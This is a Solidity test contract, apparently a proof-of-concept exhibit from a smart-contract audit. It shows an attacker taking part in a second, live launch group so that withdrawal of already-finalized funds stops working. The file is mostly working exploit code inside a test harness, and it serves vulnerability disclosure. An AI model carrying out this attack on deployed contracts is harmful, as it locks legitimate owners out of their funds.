// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L06_r2 is ExhibitHarness {
    bytes32 constant GROUP1 = "group1aaaaaaaaaaaaaaaaaaaaaaaaa";
    bytes32 constant GROUP2 = "group2aaaaaaaaaaaaaaaaaaaaaaaaa";
    bytes32 constant PART1 = "part1aaaaaaaaaaaaaaaaaaaaaaaaaa";
    bytes32 constant PART2 = "part2aaaaaaaaaaaaaaaaaaaaaaaaaa";

    function _setupCompletedGroup() internal {
        _setupLaunchGroupWithStatus(GROUP1, LaunchGroupStatus.ACTIVE);
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = PART1;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
        vm.prank(operator);
        launch.finalizeWinners(GROUP1, ids);
        vm.prank(manager);
        launch.setLaunchGroupStatus(GROUP1, LaunchGroupStatus.COMPLETED);
    }

    function _tryWithdraw() internal returns (bool ok) {
        uint256 amt = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        (ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amt)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupCompletedGroup();

        // fresh withdrawal of finalized funds works before the attack
        bool okBefore = _tryWithdraw();
        assertTrue(okBefore, "withdraw before failed");

        // a second, live launch group exists (created by manager)
        _setupLaunchGroupWithStatus(GROUP2, LaunchGroupStatus.ACTIVE);

        // attacker participates in the live group (state-changing call)
        _attacker(user2);
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP2,
            launchParticipationId: PART2,
            userId: "attackerUserIdaaaaaaaaaaaaaaaaaaaa",
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();

        // fresh withdrawal of the remaining finalized funds is now bricked
        bool okAfter = _tryWithdraw();
        assertFalse(okAfter, "withdraw still worked after attack");
    }
}
